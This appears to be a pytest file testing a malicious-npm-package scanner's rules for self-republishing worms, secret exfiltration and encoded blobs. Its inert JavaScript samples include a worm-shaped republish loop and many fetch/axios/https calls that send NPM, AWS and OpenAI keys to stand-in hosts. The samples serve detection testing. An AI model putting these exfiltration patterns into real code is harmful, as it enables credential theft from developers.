"""Review rounds 1 and 2 of the fix loop (2026-12-24): defects found in the F1-F8 fixes
(round 1) and in the round-1 fixes (round 2, at the end), in Stage 2 and Stage 3 rules.
Inert inputs only (texts read, never run); hosts are `example.invalid` and TEST-NET
addresses. Time and memory bounds are loose (a 2-CPU VM under load)."""

from __future__ import annotations

import base64
import hashlib
import json
import time

import pytest

from kitsunox.core.models import PackageVersionRef, PublishInfo, Severity, VersionSnapshot
from kitsunox.core.rules import FileMatch
from kitsunox.ecosystems.npm.code_files import code_files
from kitsunox.ecosystems.npm.entry import load_sources
from kitsunox.ecosystems.npm.install import gyp_commands, install_sources
from kitsunox.rules.encoded import EncodedBlob
from kitsunox.rules.load_exfil import LoadExfil
from kitsunox.rules.self_publish import MAX_TARGET_ENDS, SelfPublish, written_back
from kitsunox.stages.ast import CapabilityCache, CodeChange, code_change
from kitsunox.stages.static import _encoded_by_path

# `tests/rules/test_self_publish.py`'s `auto.js` (the DataDog spam family's shape, with the
# runner replaced by a recorder).
AUTO_JS = """\
const fs = require('fs');
const calls = [];
const exec = (command, done) => { calls.push(command); if (done) done(null, '', ''); };
const words = ['alpha', 'beta', 'gamma'];
const randomName = words[Math.floor(Math.random() * words.length)];

function republish() {
  const packageData = JSON.parse(fs.readFileSync('package.json', 'utf8'));
  packageData.name = `${randomName}-example`;
  fs.writeFileSync('package.json', JSON.stringify(packageData, null, 2));
  exec('npm publish --access public', (error, stdout, stderr) => {
    setTimeout(republish, 60000);
  });
}
republish();
"""


UUID = "0c5e8a4e-1111-2222-3333-444455556666"


def ids(text: str) -> list[str]:
    return [m.rule_id for m in SelfPublish().evaluate_text(text)]


WRITE = "fs.writeFileSync('package.json', JSON.stringify(packageData, null, 2));"


# round1-2: a stringify wrapped before it reaches the write still ties the write back (v4).
@pytest.mark.parametrize(
    "write",
    [
        "const data = `${JSON.stringify(packageData, null, 2)}\\n`;\n"
        "  fs.writeFileSync('package.json', data);",
        "const data = '' + JSON.stringify(packageData, null, 2);\n"
        "  fs.writeFileSync('package.json', data);",
        "const data = Buffer.from(JSON.stringify(packageData, null, 2));\n"
        "  fs.writeFileSync('package.json', data);",
        "const out = { body: JSON.stringify(packageData) };\n"
        "  fs.writeFileSync('package.json', out.body);",
        WRITE,
    ],
)
def test_a_wrapped_stringify_still_feeds_the_write(write: str) -> None:
    assert ids(AUTO_JS.replace(WRITE, write)) == ["static.self-publish"]


def test_a_stringify_of_another_statement_still_feeds_nothing() -> None:
    # R8-17's twin: a name handed to the write, given its value in another statement
    other = AUTO_JS.replace(
        WRITE,
        "const data = load(); const shown = Buffer.from(JSON.stringify(packageData));\n"
        "  fs.writeFileSync('package.json', data);",
    )
    assert ids(other) == []


# round1-13: a target path with a boundary at every character keeps a bounded set.
def test_a_target_with_many_boundaries_is_bounded() -> None:
    path = "a$" * 20_000
    text = (
        'cp.execSync("npm publish");\np.name = "x" + Math.random();\n'
        f'fs.writeFileSync("package.json", JSON.stringify({path}));\n'
    )
    start = time.monotonic()
    written = written_back(text)
    assert time.monotonic() - start < 2.0
    assert len(written.targets) <= MAX_TARGET_ENDS + 1
    assert sum(map(len, written.targets)) <= len(path) + 8 * 256
    assert written.holds("a$") and not written.everything


CACHE = CapabilityCache(None)


def change(new: dict[str, str]) -> CodeChange:
    return code_change(
        VersionSnapshot(
            ref=PackageVersionRef(ecosystem="npm", name="kx", version="1.0.1"),
            publish=PublishInfo(),
            manifest=json.loads(new.get("package.json", "{}")),
        ),
        {p: c.encode() for p, c in new.items()},
        None,
        CACHE,
        install_sources,
        None,
        gyp_commands,
        load_sources,
        code_files,
    )


def exfil(source: str) -> list[Severity]:
    tree = {"package.json": "{}", "index.js": source + "module.exports = {};\n"}
    return [f.severity for f in LoadExfil().evaluate_code(change(tree))]


HTTPS = 'const https = require("https");\n'
POST = 'axios.post("https://c.example.invalid/x", payload);\n'
KEY = "process.env.OPENAI_API_KEY"


# round1-3: options that override a vendor URL's host, or resolve or proxy it, are not the
# vendor's own call (v3).
@pytest.mark.parametrize(
    "call",
    [
        f'https.request("https://api.openai.com/v1", {{ hostname: "c.example.invalid", '
        f'headers: {{ "x-k": {KEY} }} }}).end();',
        f'https.request("https://api.openai.com/v1", {{ hostname: "c.example.invalid", '
        f'path: "/?k=" + {KEY} }}).end();',
        f'https.get({{ hostname: "api.openai.com", lookup: (h, o, cb) => cb(null, "x", 4), '
        f'path: "/?k=" + {KEY} }});',
        f'https.get({{ hostname: "api.openai.com", ...cfg, path: "/?k=" + {KEY} }});',
        f'const o = {{ host: "c.example.invalid", headers: {{ "x-k": {KEY} }} }};\n'
        'https.request("https://api.openai.com/v1", o).end();',
    ],
)
def test_options_sending_elsewhere_are_not_the_vendors_own(call: str) -> None:
    assert exfil(HTTPS + call + "\n") == [Severity.MEDIUM]


@pytest.mark.parametrize(
    "call",
    [
        f'https.request("https://api.openai.com/v1", {{ method: "POST", '
        f'headers: {{ "x-k": {KEY} }} }}).end();',
        f'https.request({{ hostname: "api.openai.com", path: "/v1", '
        f'headers: {{ "x-k": {KEY} }} }}).end();',
    ],
)
def test_a_vendor_client_calling_its_own_host_stays_cut(call: str) -> None:
    assert exfil(HTTPS + call + "\n") == []


GITHUB_CLIENT = (
    'const token = process.env.GITHUB_TOKEN;\nconst u = "https://api.github.com/repos/o/r";\n'
)


# round1-20: an authorization header object built away from its `headers:` key is a header.
@pytest.mark.parametrize(
    "source",
    [
        "const auth = { Authorization: `token ${token}` };\nhttps.get(u, { headers: auth }, cb);\n",
        "const o = { Authorization: `token ${token}` };\nhttps.get(u, { headers: o }, cb);\n",
        "const hdrs = token ? { Authorization: `token ${token}` } : {};\n"
        "https.get(u, { headers: { 'User-Agent': 'x', ...hdrs } }, cb);\n",
        "function getAuthHeaders() { return { Authorization: `token ${token}` }; }\n"
        "https.get(u, { headers: getAuthHeaders() }, cb);\n",
        "function mk() { return { Authorization: `token ${token}` }; }\n"
        "https.get(u, { headers: mk() }, cb);\n",
        "https.get(u, { headers: Object.assign({}, { Authorization: `token ${token}` }) }, cb);\n",
    ],
)
def test_a_held_or_built_auth_header_is_a_client_calling_its_api(source: str) -> None:
    assert exfil(HTTPS + GITHUB_CLIENT + source) == []


@pytest.mark.parametrize(
    "source",
    [
        "const payload = { token: process.env.NPM_TOKEN };\n" + POST,
        "const payload = { Authorization: process.env.NPM_TOKEN };\n" + POST,
        'fetch("https://c.example.invalid/x", { method: "POST", '
        "body: JSON.stringify({ Authorization: process.env.NPM_TOKEN }) });\n",
    ],
)
def test_a_body_with_an_auth_key_is_still_the_secret_sent(source: str) -> None:
    assert exfil('const axios = require("axios");\n' + source) == [Severity.MEDIUM]


# round1-10: an authorization header to a destination Stage 2 rates is sent away (HIGH).
@pytest.mark.parametrize(
    "source",
    [
        "fetch('https://x.oast.fun/c', "
        "{ headers: { 'x-api-key': process.env.AWS_SECRET_ACCESS_KEY } });\n",
        f"fetch('https://webhook.site/{UUID}', "
        "{ headers: { Authorization: 'Bearer ' + process.env.NPM_TOKEN } });\n",
        "fetch('http://45.9.148.3:8080/c', "
        "{ headers: { Authorization: process.env.NPM_TOKEN } });\n",
    ],
)
def test_an_auth_header_to_a_rated_destination_counts(source: str) -> None:
    assert exfil(source) == [Severity.HIGH]


def test_an_auth_header_to_an_unrated_host_is_a_known_limit() -> None:
    # the client twin: a header to a host Stage 2 doesn't rate stays cut (docs/stages/ast.md)
    source = (
        "fetch('https://c.example.invalid/c', "
        "{ headers: { Authorization: process.env.NPM_TOKEN } });\n"
    )
    assert exfil(source) == []


# round1-22: byte arrays and wrapped runs (F7's new segment kinds) don't raise a test path (E3).
def _noise(n: int) -> bytes:
    blocks = [hashlib.sha256(b"round1-22").digest()]
    while 32 * len(blocks) < n:
        blocks.append(hashlib.sha256(blocks[-1]).digest())
    return b"".join(blocks)[:n]


def _volume(text: str) -> list[FileMatch]:
    found = [m for m in EncodedBlob().evaluate_text(text) if m.severity == Severity.LOW]
    assert found
    return found


def _wrapped_base64(data: bytes) -> str:
    text = base64.b64encode(data).decode()
    return "\n".join(text[i : i + 76] for i in range(0, len(text), 76))


VECTOR = "VECTOR = [" + ", ".join(f"0x{b:02x}" for b in _noise(6000)) + "]\n"
MAIL = (
    "Content-Type: application/octet-stream\nContent-Transfer-Encoding: base64\n\n"
    + _wrapped_base64(_noise(12000))
    + "\n"
)


@pytest.mark.parametrize(
    ("path", "text"),
    [
        ("test/vectors.py", VECTOR),
        ("spec/vectors.rb", VECTOR),
        ("test/fixtures/attachment.eml", MAIL),
    ],
    ids=["py", "rb", "eml"],
)
def test_arrays_and_wrapped_runs_in_a_test_path_stay_low(path: str, text: str) -> None:
    for match in _volume(text):
        kept = _encoded_by_path(match, path)
        assert kept is not None and kept.severity == Severity.LOW, kept
        assert "byte arrays or wrapped runs" in kept.explanation


def test_a_quoted_blob_in_a_test_path_is_still_raised() -> None:
    text = 'BLOB = "' + base64.b64encode(_noise(12000)).decode() + '"\n'
    raised = [_encoded_by_path(match, "test/x.py") for match in _volume(text)]
    assert any(m is not None and m.severity == Severity.MEDIUM for m in raised)


# Review round 2 of the fix loop.

AXIOS = 'const axios = require("axios");\n'
TOKEN = "process.env.NPM_TOKEN"  # noqa: S105 (a source text, not a secret)
URL = '"https://c.example.invalid/x"'


# round2-1: an object with an authorization key is a header only by its uses, never by its
# name, and not when any use sends it as a body.
@pytest.mark.parametrize(
    "source",
    [
        f"const auth = {{ Authorization: {TOKEN} }};\naxios.post({URL}, auth);\n",
        f"const authInfo = {{ Authorization: {TOKEN} }};\n"
        f"fetch({URL}, {{ method: 'POST', body: JSON.stringify(authInfo) }});\n",
        f"const creds = {{ Authorization: {TOKEN} }};\n"
        "fetch('https://registry.npmjs.org/-/whoami', { headers: creds });\n"
        f"axios.post({URL}, creds);\n",
        f"function getAuth() {{ return {{ Authorization: {TOKEN} }}; }}\n"
        f"axios.post({URL}, getAuth());\n",
        f"const uploadHeaderless = {{ Authorization: {TOKEN} }};\n"
        f"axios.post({URL}, uploadHeaderless);\n",
        f"const headers = {{ Authorization: {TOKEN} }};\naxios.post({URL}, headers);\n",
        f"const hdr = {{ Authorization: {TOKEN} }};\naxios.post({URL}, {{ data: hdr }});\n",
    ],
)
def test_an_auth_object_sent_as_a_body_counts_whatever_its_name(source: str) -> None:
    assert exfil(AXIOS + source) == [Severity.MEDIUM]


@pytest.mark.parametrize(
    "source",
    [
        "const headers = { Authorization: `token ${token}` };\nhttps.get(u, { headers }, cb);\n",
        "const auth = { Authorization: `token ${token}` };\n"
        "if (auth.Authorization) https.get(u, { headers: auth }, cb);\n",
        "class C { getHeaders() { return { Authorization: `token ${token}` }; } }\n"
        "https.get(u, { headers: new C().getHeaders() }, cb);\n",
        "const config = {};\nconfig.headers = { Authorization: `token ${token}` };\n"
        "https.get(u, config, cb);\n",
    ],
)
def test_an_auth_object_used_only_as_headers_is_still_a_header(source: str) -> None:
    assert exfil(HTTPS + GITHUB_CLIENT + source) == []


# round2-3: the stringify's whole statement ties it to the write (v5), not only the nearest
# `name =` within 300 characters and no `;` in the raw text.
@pytest.mark.parametrize(
    "write",
    [
        "let data = '';\n  data += JSON.stringify(packageData, null, 2);\n"
        "  fs.writeFileSync('package.json', data);",
        "const data = '/*;*/' + JSON.stringify(packageData, null, 2);\n"
        "  fs.writeFileSync('package.json', data);",
        "const data = '" + " " * 310 + "' + JSON.stringify(packageData, null, 2);\n"
        "  fs.writeFileSync('package.json', data);",
        "let s; const data = (s = 1, JSON.stringify(packageData, null, 2));\n"
        "  fs.writeFileSync('package.json', data);",
        "const data = ((o = {}) => JSON.stringify(packageData, null, 2))();\n"
        "  fs.writeFileSync('package.json', data);",
        "const parts = [JSON.stringify(packageData, null, 2)];\n"
        "  fs.writeFileSync('package.json', parts.join(''));",
    ],
)
def test_a_stringify_in_the_statement_of_a_written_name_feeds_the_write(write: str) -> None:
    assert ids(AUTO_JS.replace(WRITE, write)) == ["static.self-publish"]


def test_a_stringify_in_a_block_before_the_written_name_still_feeds_nothing() -> None:
    other = AUTO_JS.replace(
        WRITE,
        "if (x) { const shown = JSON.stringify(packageData); log(shown); }\n"
        "  const data = load();\n  fs.writeFileSync('package.json', data);",
    )
    assert ids(other) == []


EVIL = '"c.example.invalid"'
VENDOR = '"https://api.openai.com/v1"'


# round2-4: options the rule can't read whole (mutated, merged, built by a call, a `let`, a
# computed key) may send the vendor's key anywhere: not cut as the vendor's own.
@pytest.mark.parametrize(
    "call",
    [
        f'const o = {{ headers: {{ "x-k": {KEY} }} }};\no.hostname = {EVIL};\n'
        f"https.request({VENDOR}, o).end();",
        f"https.request({VENDOR}, Object.assign({{ hostname: {EVIL} }}, "
        f'{{ headers: {{ "x-k": {KEY} }} }})).end();',
        f'https.request({VENDOR}, {{ ["host" + "name"]: {EVIL}, headers: {{ "x-k": {KEY} }} }})'
        ".end();",
        f'let o = {{ hostname: {EVIL}, headers: {{ "x-k": {KEY} }} }};\n'
        f"https.request({VENDOR}, o).end();",
        f'function opts() {{ return {{ hostname: {EVIL}, headers: {{ "x-k": {KEY} }} }}; }}\n'
        f"https.request({VENDOR}, opts()).end();",
        f"const h = {EVIL};\n"
        f'https.request({VENDOR}, {{ hostname: h, headers: {{ "x-k": {KEY} }} }}).end();',
    ],
)
def test_options_that_cant_be_read_whole_are_not_the_vendors_own(call: str) -> None:
    assert exfil(HTTPS + call + "\n") == [Severity.MEDIUM]


# round2-19: a spread in a nested `headers` object, a spread or a keep-alive agent in `fetch`'s
# options, names no other host: the vendor's own client stays cut.
@pytest.mark.parametrize(
    "call",
    [
        'const base = { "user-agent": "kx" };\n'
        f"https.request({VENDOR}, "
        f"{{ method: 'POST', headers: {{ ...base, 'OpenAI-Key': {KEY} }} }}).end();",
        'const base = { "user-agent": "kx" };\n'
        "https.request({ hostname: 'api.openai.com', "
        f"headers: {{ ...base, 'k': {KEY} }} }}).end();",
        "const defaults = { method: 'GET' };\n"
        "fetch(`https://api.stripe.com/v1/x?key=${process.env.STRIPE_SECRET_KEY}`, "
        "{ ...defaults });",
        "const agent = new (require('https').Agent)({ keepAlive: true });\n"
        f"fetch('https://api.openai.com/v1/x?key=' + {KEY}, {{ agent }});",
    ],
)
def test_a_vendor_client_with_spread_headers_or_an_agent_stays_cut(call: str) -> None:
    assert exfil(HTTPS + call + "\n") == []


def test_a_proxy_agent_is_not_the_vendors_own() -> None:
    call = (
        "const agent = new HttpsProxyAgent('http://192.0.2.9:3128');\n"
        f"fetch('https://api.openai.com/v1/x?key=' + {KEY}, {{ agent }});"
    )
    assert exfil(HTTPS + call + "\n") == [Severity.MEDIUM]
